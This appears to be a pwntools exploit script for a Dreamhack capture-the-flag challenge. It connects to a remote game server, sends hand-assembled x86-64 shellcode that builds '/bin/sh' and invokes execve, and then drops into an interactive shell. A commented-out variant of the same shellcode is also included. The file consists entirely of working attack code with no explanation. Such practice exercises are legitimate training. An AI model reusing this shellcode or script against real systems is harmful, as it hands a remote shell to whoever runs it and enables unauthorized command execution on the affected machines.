from pwn import *

context.log_level="debug"

r = remote("host3.dreamhack.games",20230)

shellcode = (
    b"\x68\x2f\x73\x68\x00"  
    b"\x58"                  
    b"\x48\xc1\xe0\x20"    

    b"\x68\x2f\x62\x69\x6e"  
    b"\x59"                  
    b"\x48\x09\xc8"                   

    b"\x50"                      
    b"\x54\x5f"                 

    b"\x48\x31\xf6"             
    b"\x48\x31\xd2"              

    b"\x6a\x3b\x58"             
    b"\x0f\x05"                  
)
# shellcode = (
#     b"\x68\x2f\x73\x68\x00\x68\x2f\x62\x69\x6e\x58\x50\x54\x5f"
#     b"\x48\x31\xf6\x48\x31\xd2\x6a\x3b\x58\x0f\x05"
# )
r.sendafter(b"Give me your shellcode > ",shellcode)
r.interactive()